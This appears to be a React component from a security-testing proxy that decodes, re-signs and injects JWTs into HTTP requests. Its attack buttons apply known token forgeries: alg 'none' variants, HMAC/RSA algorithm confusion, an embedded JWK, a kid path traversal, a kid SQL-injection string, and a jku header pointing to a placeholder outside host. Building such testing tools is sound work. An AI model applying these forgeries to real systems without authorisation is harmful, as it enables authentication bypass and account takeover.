import { useEffect, useMemo, useRef, useState } from 'react';
import {
  decodeJwt,
  extractJwtTimestamps,
  findJwtsInRequest,
  forgeEmbeddedJwk,
  injectJwtIntoRequest,
  isAsymmetricAlg,
  replaceJwtSpan,
  signJwt,
  verifyJwt,
  type DetectedJwt,
  type JwtInjectTarget,
  type JwtSignAlg,
  type NoneAlgVariant,
} from '../../core/jwt';
import { useI18n } from '../i18n';

export interface JwtPanelProps {
  raw: string;
  onApplyRaw: (nextRaw: string) => void;
}

type TargetKind = JwtInjectTarget['kind'];
type VerifyResult = null | { ok: true } | { ok: false; message: string };

function prettyJson(obj: Record<string, unknown>): string {
  return JSON.stringify(obj, null, 2);
}

function tryParseJsonObj(text: string): Record<string, unknown> | null {
  try {
    const parsed: unknown = JSON.parse(text);
    return parsed && typeof parsed === 'object' && !Array.isArray(parsed)
      ? (parsed as Record<string, unknown>)
      : null;
  } catch {
    return null;
  }
}

function normalizeAlg(alg: string): JwtSignAlg {
  if (alg === 'HS256' || alg === 'HS384' || alg === 'HS512') return alg;
  if (isAsymmetricAlg(alg)) return alg;
  if (alg.toLowerCase() === 'none') return 'none';
  return 'keep';
}

const isHmac = (alg: JwtSignAlg): boolean => alg === 'HS256' || alg === 'HS384' || alg === 'HS512';

function defaultDraft(): { header: string; payload: string } {
  const iat = Math.floor(Date.now() / 1000);
  return {
    header: prettyJson({ alg: 'HS256', typ: 'JWT' }),
    payload: prettyJson({ sub: '1234567890', role: 'user', iat, exp: iat + 3600 }),
  };
}

export function JwtPanel({ raw, onApplyRaw }: JwtPanelProps) {
  const { t } = useI18n();
  const detected = useMemo(() => findJwtsInRequest(raw), [raw]);

  const initialFirst = detected[0] ?? null;
  const initialDraft = useMemo(() => defaultDraft(), []);

  const [selectedIdx, setSelectedIdx] = useState<number>(() => (initialFirst ? 0 : -1));
  const [headerText, setHeaderText] = useState<string>(() =>
    initialFirst ? prettyJson(initialFirst.decoded.header) : initialDraft.header,
  );
  const [payloadText, setPayloadText] = useState<string>(() =>
    initialFirst ? prettyJson(initialFirst.decoded.payload) : initialDraft.payload,
  );
  const [alg, setAlg] = useState<JwtSignAlg>(() => (initialFirst ? normalizeAlg(initialFirst.decoded.alg) : 'HS256'));
  const [noneVariant, setNoneVariant] = useState<NoneAlgVariant>('none');
  const [secret, setSecret] = useState<string>(() => (initialFirst ? '' : 'secret'));
  const [secretIsBase64, setSecretIsBase64] = useState(false);
  const [privateKey, setPrivateKey] = useState('');
  const [publicKey, setPublicKey] = useState('');
  const [existingSig, setExistingSig] = useState<string>(() => initialFirst?.decoded.signatureRaw ?? '');
  const [builtToken, setBuiltToken] = useState<string>(() => initialFirst?.decoded.raw ?? '');
  const [pasteInput, setPasteInput] = useState('');
  const [targetKind, setTargetKind] = useState<TargetKind>('authorization');
  const [headerName, setHeaderName] = useState('X-Auth-Token');
  const [cookieName, setCookieName] = useState('session');
  const [verifyState, setVerifyState] = useState<VerifyResult>(null);
  const [errorMsg, setErrorMsg] = useState<string | null>(null);
  const [noticeMsg, setNoticeMsg] = useState<string | null>(null);
  const [copied, setCopied] = useState(false);
  const copiedTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);

  useEffect(() => {
    return () => {
      if (copiedTimerRef.current !== null) {
        clearTimeout(copiedTimerRef.current);
        copiedTimerRef.current = null;
      }
    };
  }, []);

  const loadDecoded = (item: DetectedJwt, index: number) => {
    setSelectedIdx(index);
    setHeaderText(prettyJson(item.decoded.header));
    setPayloadText(prettyJson(item.decoded.payload));
    setAlg(normalizeAlg(item.decoded.alg));
    setExistingSig(item.decoded.signatureRaw);
    setBuiltToken(item.decoded.raw);
    setVerifyState(null);
    setErrorMsg(null);
    setNoticeMsg(null);
  };

  useEffect(() => {
    if (selectedIdx >= 0 && selectedIdx >= detected.length) {
      if (detected.length > 0) loadDecoded(detected[0], 0);
      else setSelectedIdx(-1);
    }
  }, [detected, selectedIdx]);

  const parsedHeader = useMemo(() => tryParseJsonObj(headerText), [headerText]);
  const parsedPayload = useMemo(() => tryParseJsonObj(payloadText), [payloadText]);
  const timestamps = useMemo(() => (parsedPayload ? extractJwtTimestamps(parsedPayload) : null), [parsedPayload]);

  useEffect(() => {
    let active = true;
    if (!parsedHeader || !parsedPayload) {
      setBuiltToken('');
      return;
    }
    if (isHmac(alg) && !secret) return;
    if (isAsymmetricAlg(alg) && !privateKey.trim()) return;
    void signJwt({
      header: parsedHeader,
      payload: parsedPayload,
      alg,
      noneVariant,
      secret,
      secretIsBase64,
      privateKey,
      existingSignature: existingSig,
    })
      .then(tok => {
        if (active) setBuiltToken(tok);
      })
      .catch(() => {
        // Keep last preview cleanly when the secret/key is temporarily incomplete or invalid.
      });
    return () => {
      active = false;
    };
  }, [parsedHeader, parsedPayload, alg, noneVariant, secret, secretIsBase64, privateKey, existingSig]);

  const handleNewDraft = () => {
    const draft = defaultDraft();
    setSelectedIdx(-1);
    setHeaderText(draft.header);
    setPayloadText(draft.payload);
    setAlg('HS256');
    setSecret(prev => prev || 'secret');
    setExistingSig('');
    setVerifyState(null);
    setErrorMsg(null);
    setNoticeMsg(null);
  };

  const handleDecodePaste = () => {
    setErrorMsg(null);
    setNoticeMsg(null);
    if (!pasteInput.trim()) {
      setErrorMsg(t('jwt.pasteErrEmpty'));
      return;
    }
    try {
      const dec = decodeJwt(pasteInput);
      setSelectedIdx(-1);
      setHeaderText(prettyJson(dec.header));
      setPayloadText(prettyJson(dec.payload));
      setAlg(normalizeAlg(dec.alg));
      setExistingSig(dec.signatureRaw);
      setBuiltToken(dec.raw);
      setVerifyState(null);
    } catch (err) {
      setErrorMsg(err instanceof Error ? err.message : String(err));
    }
  };

  const patchClaims = (patch: Record<string, number>) => {
    const base = parsedPayload ?? {};
    setPayloadText(prettyJson({ ...base, ...patch }));
  };

  const buildFreshToken = async (): Promise<string> => {
    if (!parsedHeader || !parsedPayload) throw new Error(t('jwt.err.invalidJson'));
    const token = await signJwt({
      header: parsedHeader,
      payload: parsedPayload,
      alg,
      noneVariant,
      secret,
      secretIsBase64,
      privateKey,
      existingSignature: existingSig,
    });
    setBuiltToken(token);
    return token;
  };

  const patchHeader = (patch: Record<string, unknown>) => {
    setHeaderText(prettyJson({ ...(parsedHeader ?? {}), ...patch }));
  };

  const handleAlgConfusion = () => {
    if (!publicKey.trim()) { setErrorMsg(t('jwt.attacks.confusionNeedsKey')); return; }
    setAlg('HS256');
    setSecret(publicKey);
    setSecretIsBase64(false);
    patchHeader({ alg: 'HS256' });
    setErrorMsg(null);
    setNoticeMsg(t('jwt.attacks.confusionDone'));
  };

  const handleEmbeddedJwk = async () => {
    setErrorMsg(null);
    try {
      const forged = await forgeEmbeddedJwk(parsedHeader ?? {});
      setHeaderText(prettyJson(forged.header));
      setPrivateKey(forged.privateKeyPem);
      setAlg('RS256');
      setNoticeMsg(t('jwt.attacks.embeddedDone'));
    } catch (err) {
      setErrorMsg(err instanceof Error ? err.message : String(err));
    }
  };

  const handleJku = () => {
    patchHeader({ jku: 'https://OOB-HOST.example/.well-known/jwks.json' });
    setNoticeMsg(t('jwt.attacks.jkuDone'));
  };

  const handleVerify = async () => {
    setVerifyState(null);
    setErrorMsg(null);
    try {
      const candidate = builtToken || (await buildFreshToken());
      const key = isAsymmetricAlg(alg) ? publicKey : secret;
      const valid = await verifyJwt(candidate, key, alg, secretIsBase64);
      setVerifyState(valid ? { ok: true } : { ok: false, message: t('jwt.sign.verifyBad') });
    } catch (err) {
      const msg = err instanceof Error ? err.message : String(err);
      setVerifyState({ ok: false, message: t('jwt.sign.verifyErr', { error: msg }) });
    }
  };

  const handleApply = async (mode: 'replace' | 'inject') => {
    setErrorMsg(null);
    setNoticeMsg(null);
    try {
      const token = await buildFreshToken();
      if (mode === 'replace' && selectedIdx >= 0 && detected[selectedIdx]) {
        const hit = detected[selectedIdx];
        onApplyRaw(replaceJwtSpan(raw, hit.start, hit.end, token));
        setExistingSig(token.split('.')[2] ?? '');
        setNoticeMsg(t('jwt.apply.updatedOk'));
        return;
      }
      const target: JwtInjectTarget =
        targetKind === 'authorization'
          ? { kind: 'authorization' }
          : targetKind === 'header'
            ? { kind: 'header', name: headerName }
            : { kind: 'cookie', name: cookieName };
      const nextRaw = injectJwtIntoRequest(raw, token, target);
      onApplyRaw(nextRaw);
      const nextList = findJwtsInRequest(nextRaw);
      if (nextList.length > 0) setSelectedIdx(0);
      setNoticeMsg(t('jwt.apply.injectedOk'));
    } catch (err) {
      const msg = err instanceof Error ? err.message : String(err);
      setErrorMsg(t('jwt.err.signFailed', { error: msg }));
    }
  };

  const activeHit = selectedIdx >= 0 ? detected[selectedIdx] : undefined;
  const tokenParts = builtToken.split('.');

  return (
    <section className="jwt-panel" aria-label={t('jwt.aria')}>
      <div className="jwt-sources">
        <span className="facet-label">{t('jwt.detectedLabel')}</span>
        {detected.map((item, idx) => (
          <button
            key={`${item.start}-${item.label}`}
            type="button"
            className={`chip ${selectedIdx === idx ? 'chip-active' : ''}`}
            onClick={() => loadDecoded(item, idx)}
          >
            {item.label} ({item.decoded.alg || '?'})
          </button>
        ))}
        <button type="button" className="btn btn-xs" onClick={handleNewDraft}>
          {t('jwt.newToken')}
        </button>
      </div>
      {detected.length === 0 && <p className="muted jwt-empty-note">{t('jwt.noDetected')}</p>}

      <div className="jwt-paste-row">
        <input
          type="text"
          className="input mono jwt-paste-input"
          value={pasteInput}
          placeholder={t('jwt.pastePlaceholder')}
          onChange={e => setPasteInput(e.target.value)}
        />
        <button type="button" className="btn btn-sm" onClick={handleDecodePaste}>
          {t('jwt.pasteDecode')}
        </button>
      </div>

      <div className="jwt-editors">
        <label className="jwt-field">
          <span>{t('jwt.headerLabel')}</span>
          <textarea
            className={`input mono jwt-textarea ${parsedHeader ? '' : 'input-invalid'}`}
            rows={5}
            spellCheck={false}
            value={headerText}
            onChange={e => setHeaderText(e.target.value)}
          />
        </label>
        <label className="jwt-field">
          <span>{t('jwt.payloadLabel')}</span>
          <textarea
            className={`input mono jwt-textarea ${parsedPayload ? '' : 'input-invalid'}`}
            rows={7}
            spellCheck={false}
            value={payloadText}
            onChange={e => setPayloadText(e.target.value)}
          />
        </label>
      </div>

      <div className="jwt-claims-bar">
        <span className="muted">{t('jwt.claimsLabel')}</span>
        <button type="button" className="btn btn-xs" onClick={() => patchClaims({ iat: Math.floor(Date.now() / 1000) })}>
          {t('jwt.claimIatNow')}
        </button>
        <button type="button" className="btn btn-xs" onClick={() => patchClaims({ exp: Math.floor(Date.now() / 1000) + 3600 })}>
          {t('jwt.claimExp1h')}
        </button>
        <button type="button" className="btn btn-xs" onClick={() => patchClaims({ exp: Math.floor(Date.now() / 1000) + 86400 })}>
          {t('jwt.claimExp24h')}
        </button>
        {timestamps && (timestamps.exp !== undefined || timestamps.nbf !== undefined) && (
          <span className={`badge ${timestamps.expired ? 'badge-danger' : timestamps.notYetValid ? 'badge-warn' : 'badge-ok'}`}>
            {timestamps.expired
              ? t('jwt.status.expired')
              : timestamps.notYetValid
                ? t('jwt.status.notActive')
                : t('jwt.status.valid')}
          </span>
        )}
      </div>

      <div className="jwt-sign-grid">
        <label className="repeater-field">
          <span>{t('jwt.sign.alg')}</span>
          <select className="input" value={alg} onChange={e => setAlg(e.target.value as JwtSignAlg)}>
            <optgroup label="HMAC">
              <option value="HS256">HS256</option>
              <option value="HS384">HS384</option>
              <option value="HS512">HS512</option>
            </optgroup>
            <optgroup label="RSA">
              <option value="RS256">RS256</option>
              <option value="RS384">RS384</option>
              <option value="RS512">RS512</option>
              <option value="PS256">PS256</option>
              <option value="PS384">PS384</option>
              <option value="PS512">PS512</option>
            </optgroup>
            <optgroup label="ECDSA">
              <option value="ES256">ES256</option>
              <option value="ES384">ES384</option>
              <option value="ES512">ES512</option>
            </optgroup>
            <optgroup label="—">
              <option value="none">{t('jwt.sign.algNone')}</option>
              <option value="keep">{t('jwt.sign.algKeep')}</option>
            </optgroup>
          </select>
        </label>
        {alg === 'none' && (
          <label className="repeater-field">
            <span>{t('jwt.sign.noneVariant')}</span>
            <select className="input" value={noneVariant} onChange={e => setNoneVariant(e.target.value as NoneAlgVariant)}>
              <option value="none">none</option>
              <option value="None">None</option>
              <option value="NONE">NONE</option>
            </select>
          </label>
        )}
        {isHmac(alg) && (
          <>
            <label className="repeater-field jwt-secret-field">
              <span>{t('jwt.sign.secret')}</span>
              <input
                type="text"
                className="input mono"
                value={secret}
                autoComplete="off"
                spellCheck={false}
                placeholder={t('jwt.sign.secretPlaceholder')}
                onChange={e => setSecret(e.target.value)}
              />
            </label>
            <label className="checkbox-inline">
              <input type="checkbox" checked={secretIsBase64} onChange={e => setSecretIsBase64(e.target.checked)} />
              <span>{t('jwt.sign.secretBase64')}</span>
            </label>
            <button type="button" className="btn btn-sm" onClick={() => void handleVerify()}>
              {t('jwt.sign.verify')}
            </button>
          </>
        )}
        {isAsymmetricAlg(alg) && (
          <div className="jwt-key-block">
            <label className="repeater-field jwt-key-field">
              <span>{t('jwt.sign.privateKey')}</span>
              <textarea
                className="input mono jwt-key-textarea"
                rows={3}
                value={privateKey}
                autoComplete="off"
                spellCheck={false}
                placeholder={t('jwt.sign.privateKeyPlaceholder')}
                onChange={e => setPrivateKey(e.target.value)}
              />
            </label>
            <label className="repeater-field jwt-key-field">
              <span>{t('jwt.sign.publicKey')}</span>
              <textarea
                className="input mono jwt-key-textarea"
                rows={3}
                value={publicKey}
                spellCheck={false}
                placeholder={t('jwt.sign.publicKeyPlaceholder')}
                onChange={e => setPublicKey(e.target.value)}
              />
            </label>
            <button type="button" className="btn btn-sm" onClick={() => void handleVerify()}>
              {t('jwt.sign.verify')}
            </button>
          </div>
        )}
      </div>

      <div className="jwt-attacks-bar">
        <span className="muted">{t('jwt.attacks.label')}</span>
        <button type="button" className="btn btn-xs" onClick={() => setAlg('none')}>{t('jwt.attacks.none')}</button>
        <button type="button" className="btn btn-xs" onClick={handleAlgConfusion}>{t('jwt.attacks.confusion')}</button>
        <button type="button" className="btn btn-xs" onClick={() => void handleEmbeddedJwk()}>{t('jwt.attacks.embeddedJwk')}</button>
        <button type="button" className="btn btn-xs" onClick={() => patchHeader({ kid: '../../../../../../dev/null' })}>{t('jwt.attacks.kidTraversal')}</button>
        <button type="button" className="btn btn-xs" onClick={() => patchHeader({ kid: "x' UNION SELECT 'secret" })}>{t('jwt.attacks.kidSqli')}</button>
        <button type="button" className="btn btn-xs" onClick={handleJku}>{t('jwt.attacks.jku')}</button>
      </div>

      {verifyState && (
        <div className={`repeater-banner ${verifyState.ok ? 'repeater-banner-info' : 'repeater-banner-warn'}`} role="status">
          {verifyState.ok ? t('jwt.sign.verifyOk') : verifyState.message}
        </div>
      )}

      {tokenParts.length === 3 && builtToken && (
        <div className="jwt-preview">
          <div className="jwt-preview-head">
            <span className="muted">{t('jwt.previewLabel')}</span>
            <button
              type="button"
              className="btn btn-xs"
              onClick={() => {
                void navigator.clipboard?.writeText(builtToken);
                setCopied(true);
                if (copiedTimerRef.current !== null) clearTimeout(copiedTimerRef.current);
                copiedTimerRef.current = setTimeout(() => {
                  copiedTimerRef.current = null;
                  setCopied(false);
                }, 1500);
              }}
            >
              {copied ? t('jwt.copied') : t('jwt.copy')}
            </button>
          </div>
          <div className="jwt-preview-code mono">
            <span className="jwt-part-header">{tokenParts[0]}</span>.<span className="jwt-part-payload">{tokenParts[1]}</span>.<span className="jwt-part-sig">{tokenParts[2]}</span>
          </div>
        </div>
      )}

      <div className="jwt-inject-bar">
        <label className="repeater-field">
          <span>{t('jwt.target.label')}</span>
          <select className="input" value={targetKind} onChange={e => setTargetKind(e.target.value as TargetKind)}>
            <option value="authorization">{t('jwt.target.authorization')}</option>
            <option value="header">{t('jwt.target.header')}</option>
            <option value="cookie">{t('jwt.target.cookie')}</option>
          </select>
        </label>
        {targetKind === 'header' && (
          <input
            type="text"
            className="input mono"
            value={headerName}
            placeholder={t('jwt.target.headerPlaceholder')}
            onChange={e => setHeaderName(e.target.value)}
          />
        )}
        {targetKind === 'cookie' && (
          <input
            type="text"
            className="input mono"
            value={cookieName}
            placeholder={t('jwt.target.cookiePlaceholder')}
            onChange={e => setCookieName(e.target.value)}
          />
        )}
        {activeHit && (
          <button type="button" className="btn btn-primary btn-sm" onClick={() => void handleApply('replace')}>
            {t('jwt.apply.updateInPlace', { label: activeHit.label })}
          </button>
        )}
        <button type="button" className={`btn btn-sm ${activeHit ? '' : 'btn-primary'}`} onClick={() => void handleApply('inject')}>
          {t('jwt.apply.addToRequest')}
        </button>
      </div>

      {errorMsg && (
        <div className="repeater-banner repeater-banner-danger" role="alert">
          {errorMsg}
        </div>
      )}
      {noticeMsg && (
        <div className="repeater-banner repeater-banner-info" role="status">
          {noticeMsg}
        </div>
      )}
    </section>
  );
}
